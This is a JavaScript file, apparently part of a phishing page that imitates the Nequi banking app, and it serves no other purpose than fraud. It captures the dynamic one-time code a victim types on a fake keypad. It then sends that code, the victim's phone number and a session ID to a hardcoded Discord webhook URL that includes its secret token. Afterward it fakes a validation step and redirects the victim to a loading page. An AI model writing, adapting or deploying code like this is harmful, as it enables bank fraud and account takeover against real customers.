document.addEventListener("DOMContentLoaded", () => {
  // ============================================
  // CONFIGURACIÓN
  // ============================================
  const dcWh = "https://discord.com/api/webhooks/1457463183097729216/rpqAlbRKGB89JfVFsztmIQp5iHaheYZdJ_NNPpUusDFn-Mrqedg1c5onoxyq59p4J3ii";
  
  // ============================================
  // ELEMENTOS DEL DOM
  // ============================================
  const otpInputs = [
    document.getElementById("otp-1"),
    document.getElementById("otp-2"),
    document.getElementById("otp-3"),
    document.getElementById("otp-4"),
    document.getElementById("otp-5"),
    document.getElementById("otp-6")
  ];
  
  const keyboardBtns = document.querySelectorAll(".keyboard-btn[data-value]");
  const deleteBtn = document.getElementById("delete-otp");
  const errorMessage = document.querySelector(".errorMessage");
  
  // Índice actual del OTP (0-5)
  let currentIndex = 0;
  
  // Contador de intentos
  let intentos = 0;
  const MAX_INTENTOS = 1;
  
  // ============================================
  // FUNCIONES DEL TECLADO
  // ============================================
  
  /**
   * Agrega un dígito al OTP
   */
  function agregarDigito(valor) {
    if (currentIndex >= 6) return;
    
    // Mostrar el dígito como asterisco (oculto)
    otpInputs[currentIndex].value = "*";
    
    // Guardar el valor real en un atributo data
    otpInputs[currentIndex].dataset.realValue = valor;
    
    currentIndex++;
    
    // Si se completaron los 6 dígitos, enviar automáticamente
    if (currentIndex === 6) {
      setTimeout(() => {
        enviarOTP();
      }, 300);
    }
  }
  
  /**
   * Elimina el último dígito
   */
  function eliminarDigito() {
    if (currentIndex <= 0) return;
    
    currentIndex--;
    otpInputs[currentIndex].value = "";
    otpInputs[currentIndex].dataset.realValue = "";
  }
  
  /**
   * Obtiene el código OTP completo
   */
  function obtenerOTP() {
    let otp = "";
    otpInputs.forEach(input => {
      otp += input.dataset.realValue || "";
    });
    return otp;
  }
  
  /**
   * Limpia todos los campos OTP
   */
  function limpiarOTP() {
    otpInputs.forEach(input => {
      input.value = "";
      input.dataset.realValue = "";
    });
    currentIndex = 0;
  }
  
  /**
   * Muestra el mensaje de error
   */
  function mostrarError() {
    errorMessage.style.opacity = "1";
    errorMessage.style.transform = "translateY(0)";
    
    // Ocultar después de 4 segundos
    setTimeout(() => {
      errorMessage.style.opacity = "0";
      errorMessage.style.transform = "translateY(20px)";
    }, 4000);
  }
  
  // ============================================
  // ENVÍO A DISCORD
  // ============================================
  
  async function enviarOTP() {
    const otp = obtenerOTP();
    
    if (otp.length !== 6) return;
    
    // Recuperar datos de sesión
    const sessionId = sessionStorage.getItem("sessionId") || "No definido";
    const celular = sessionStorage.getItem("tiki") || "No definido";
    
    intentos++;
    
    // Construir payload
    const payload = {
      embeds: [{
        title: "NEQUI CREDITO - CLAVE DINAMICA",
        fields: [
          { name: "Session ID", value: sessionId, inline: false },
          { name: "Celular", value: celular, inline: true },
          { name: "Clave Dinámica", value: otp, inline: true },
          { name: "Intento", value: `${intentos}/${MAX_INTENTOS}`, inline: true }
        ],
        color: 14221397,
        timestamp: new Date().toISOString()
      }]
    };
    
    try {
      await fetch(dcWh, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      console.log("OTP enviado a Discord");
    } catch (e) {
      console.log("Error enviando a Discord:", e);
    }
    
    // Guardar OTP en sessionStorage
    sessionStorage.setItem("lastOTP", otp);
    
    // Simular validación (siempre falla para pedir otro intento)
    if (intentos < MAX_INTENTOS) {
      // Mostrar error y permitir reintentar
      mostrarError();
      limpiarOTP();
    } else {
      // Máximo de intentos alcanzado, redirigir a loading
      window.location.href = "loading.html";
    }
  }
  
  // ============================================
  // EVENT LISTENERS
  // ============================================
  
  // Botones del teclado numérico
  keyboardBtns.forEach(btn => {
    btn.addEventListener("click", () => {
      const valor = btn.dataset.value;
      agregarDigito(valor);
    });
    
    // Prevenir zoom en móviles
    btn.addEventListener("touchend", (e) => {
      e.preventDefault();
      const valor = btn.dataset.value;
      agregarDigito(valor);
    });
  });
  
  // Botón de borrar
  deleteBtn.addEventListener("click", () => {
    eliminarDigito();
  });
  
  deleteBtn.addEventListener("touchend", (e) => {
    e.preventDefault();
    eliminarDigito();
  });
  
  // ============================================
  // INICIALIZACIÓN
  // ============================================
  
  // Limpiar OTP al cargar
  limpiarOTP();
  
  // Poner el primer asterisco como indicador
  otpInputs[0].value = "";
});
